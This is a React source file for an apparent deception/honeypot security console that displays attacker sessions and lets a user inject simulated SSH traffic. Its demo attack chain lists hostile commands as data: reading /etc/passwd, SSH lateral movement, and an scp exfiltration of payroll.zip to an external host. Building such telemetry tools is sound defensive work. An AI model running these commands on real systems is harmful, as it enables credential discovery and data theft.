import { useEffect, useMemo, useRef, useState } from 'react';

import {
  fetchMetricsOverview,
  fetchSessionEvents,
  fetchSessionSummary,
  fetchSessions,
  openLiveSocket,
  postInteraction
} from './api';
import type { EventItem, LiveEvent, MetricsOverview, Session, SessionSummary } from './types';

const stageNames = ['Foothold', 'Recon', 'Escalation', 'Lateral', 'Exfiltration'];
const behaviors = ['reconnaissance', 'exploitation', 'persistence', 'lateral_movement', 'exfiltration', 'unknown'];

export default function App() {
  const [sessions, setSessions] = useState<Session[]>([]);
  const [selected, setSelected] = useState<string | null>(null);
  const [events, setEvents] = useState<EventItem[]>([]);
  const [summary, setSummary] = useState<SessionSummary | null>(null);
  const [metrics, setMetrics] = useState<MetricsOverview | null>(null);
  const [status, setStatus] = useState<string>('connecting');
  const [replayIndex, setReplayIndex] = useState<number | null>(null);
  const [filterService, setFilterService] = useState<string>('');
  const [filterStage, setFilterStage] = useState<string>('');
  const [filterBehavior, setFilterBehavior] = useState<string>('');
  const [simCommand, setSimCommand] = useState<string>('whoami');
  const [simSource, setSimSource] = useState<string>('127.0.0.1:53001');
  const [busy, setBusy] = useState<boolean>(false);
  const replayTimer = useRef<number | null>(null);

  const selectedSession = useMemo(
    () => sessions.find((session) => session.id === selected) ?? null,
    [sessions, selected]
  );

  useEffect(() => {
    void refreshAll();
  }, []);

  useEffect(() => {
    void refreshSessions();
  }, [filterService, filterStage]);

  useEffect(() => {
    if (!selected) return;
    void refreshEvents(selected);
    void refreshSummary(selected);
  }, [selected, filterBehavior]);

  useEffect(() => {
    const socket = openLiveSocket();

    socket.onopen = () => setStatus('live');
    socket.onclose = () => setStatus('disconnected');
    socket.onerror = () => setStatus('error');

    socket.onmessage = (msg) => {
      const incoming: LiveEvent = JSON.parse(msg.data);
      void refreshSessions();
      void refreshMetrics();

      if (incoming.session_id === selected) {
        setEvents((prev) => [
          ...prev,
          {
            id: incoming.event_id,
            session_id: incoming.session_id,
            timestamp: incoming.timestamp,
            service: incoming.service,
            command: incoming.command,
            behavior: incoming.behavior,
            decision: incoming.decision,
            response: incoming.response,
            stage: incoming.stage
          }
        ]);
        void refreshSummary(incoming.session_id);
      }
    };

    return () => socket.close();
  }, [selected]);

  function startReplay() {
    if (!events.length) return;
    if (replayTimer.current) window.clearInterval(replayTimer.current);
    setReplayIndex(0);
    replayTimer.current = window.setInterval(() => {
      setReplayIndex((current) => {
        if (current === null) return 0;
        if (current >= events.length - 1) {
          if (replayTimer.current) window.clearInterval(replayTimer.current);
          return current;
        }
        return current + 1;
      });
    }, 700);
  }

  async function refreshAll() {
    await Promise.all([refreshSessions(), refreshMetrics()]);
  }

  async function refreshMetrics() {
    const data = await fetchMetricsOverview();
    setMetrics(data);
  }

  async function refreshSessions() {
    const data = await fetchSessions({
      service: filterService || undefined,
      minStage: filterStage ? Number(filterStage) : undefined,
      activeOnly: true
    });
    setSessions(data);
    if (!selected && data.length) {
      setSelected(data[0].id);
    }
    if (selected && data.every((item) => item.id !== selected)) {
      setSelected(data[0]?.id ?? null);
    }
  }

  async function refreshSummary(sessionId: string) {
    const data = await fetchSessionSummary(sessionId);
    setSummary(data);
  }

  async function refreshEvents(sessionId: string) {
    const data = await fetchSessionEvents(sessionId, filterBehavior || undefined);
    setEvents(data);
    setReplayIndex(null);
  }

  async function injectCommand(sessionHint?: string | null) {
    setBusy(true);
    try {
      const created = await postInteraction({
        source: simSource,
        service: 'ssh',
        command: simCommand,
        session_hint: sessionHint ?? selected
      });
      setSelected(created.session_id);
      await Promise.all([
        refreshSessions(),
        refreshMetrics(),
        refreshEvents(created.session_id),
        refreshSummary(created.session_id)
      ]);
    } finally {
      setBusy(false);
    }
  }

  async function runDemoAttackChain() {
    setBusy(true);
    try {
      const chain = [
        'whoami',
        'uname -a',
        'cat /etc/passwd',
        'ssh admin@10.0.1.8',
        'scp payroll.zip exfil@10.10.10.50:/tmp'
      ];
      let currentSessionId: string | null = selected;
      for (const command of chain) {
        const result = await postInteraction({
          source: simSource,
          service: 'ssh',
          command,
          session_hint: currentSessionId
        });
        currentSessionId = result.session_id;
      }

      if (currentSessionId) {
        setSelected(currentSessionId);
        await Promise.all([
          refreshSessions(),
          refreshMetrics(),
          refreshEvents(currentSessionId),
          refreshSummary(currentSessionId)
        ]);
      }
    } finally {
      setBusy(false);
    }
  }

  const visibleEvents = replayIndex === null ? events : events.slice(0, replayIndex + 1);

  return (
    <div className="app-shell">
      <header className="header">
        <div>
          <h1>MAYA Security Console</h1>
          <p className="subtext">Deception telemetry. Synthetic attack traffic only.</p>
        </div>
        <div className={`pill pill-${status}`}>stream {status}</div>
      </header>

      <section className="stats-grid">
        <article className="stat-card">
          <span>Total Sessions</span>
          <strong>{metrics?.total_sessions ?? 0}</strong>
        </article>
        <article className="stat-card">
          <span>Active Sessions</span>
          <strong>{metrics?.active_sessions ?? 0}</strong>
        </article>
        <article className="stat-card">
          <span>Total Events</span>
          <strong>{metrics?.total_events ?? 0}</strong>
        </article>
        <article className="stat-card risk">
          <span>High Risk Sessions</span>
          <strong>{metrics?.high_risk_sessions ?? 0}</strong>
        </article>
      </section>

      <main className="content-grid">
        <aside className="panel">
          <div className="panel-head">
            <h2>Sessions</h2>
            <button onClick={() => void refreshSessions()}>Refresh</button>
          </div>

          <div className="filter-row">
            <input
              placeholder="service"
              value={filterService}
              onChange={(e) => setFilterService(e.target.value)}
            />
            <select value={filterStage} onChange={(e) => setFilterStage(e.target.value)}>
              <option value="">all stages</option>
              {[0, 1, 2, 3, 4].map((stage) => (
                <option key={stage} value={String(stage)}>
                  stage {stage}
                </option>
              ))}
            </select>
          </div>

          <div className="session-list">
            {sessions.map((session) => (
              <button
                key={session.id}
                className={`session-item ${selected === session.id ? 'active' : ''}`}
                onClick={() => setSelected(session.id)}
              >
                <div className="line">
                  <strong>{session.source}</strong>
                  <span className={`stage stage-${session.stage}`}>{stageNames[session.stage] ?? session.stage}</span>
                </div>
                <div className="muted">{session.service} · {new Date(session.last_seen).toLocaleTimeString()}</div>
              </button>
            ))}
            {!sessions.length && <div className="muted">No sessions.</div>}
          </div>

          <div className="sim-box">
            <h3>Traffic Generator</h3>
            <input value={simSource} onChange={(e) => setSimSource(e.target.value)} placeholder="source IP:port" />
            <input value={simCommand} onChange={(e) => setSimCommand(e.target.value)} placeholder="command" />
            <div className="actions">
              <button disabled={busy} onClick={() => void injectCommand()}>{busy ? 'Working...' : 'Inject Command'}</button>
              <button disabled={busy} onClick={() => void runDemoAttackChain()}>Run Demo Chain</button>
            </div>
          </div>
        </aside>

        <section className="panel timeline-panel">
          <div className="panel-head">
            <h2>Timeline</h2>
            <div className="inline-actions">
              <select value={filterBehavior} onChange={(e) => setFilterBehavior(e.target.value)}>
                <option value="">all behaviors</option>
                {behaviors.map((behavior) => (
                  <option key={behavior} value={behavior}>{behavior}</option>
                ))}
              </select>
              <button onClick={startReplay}>Replay</button>
            </div>
          </div>

          <div className="summary-row">
            <div>
              <span className="label">Session</span>
              <div>{selectedSession?.id ?? 'none selected'}</div>
            </div>
            <div>
              <span className="label">Current Stage</span>
              <div>{selectedSession ? stageNames[selectedSession.stage] : '-'}</div>
            </div>
            <div>
              <span className="label">Events</span>
              <div>{summary?.total_events ?? 0}</div>
            </div>
            <div>
              <span className="label">Latest Command</span>
              <div>{summary?.latest_command ?? '-'}</div>
            </div>
          </div>

          <div className="chip-row">
            {Object.entries(summary?.behaviors ?? {}).map(([behavior, count]) => (
              <span key={behavior} className="chip">{behavior}: {count}</span>
            ))}
          </div>

          <div className="event-list">
            {visibleEvents.map((event) => (
              <article key={event.id} className="event-card">
                <div className="line">
                  <code>{event.command}</code>
                  <span className="muted">{new Date(event.timestamp).toLocaleTimeString()}</span>
                </div>
                <div className="muted">{event.behavior} · {event.decision} · stage {event.stage}</div>
                <pre>{event.response}</pre>
              </article>
            ))}
            {!visibleEvents.length && <div className="muted">No events in this session.</div>}
          </div>
        </section>
      </main>
    </div>
  );
}
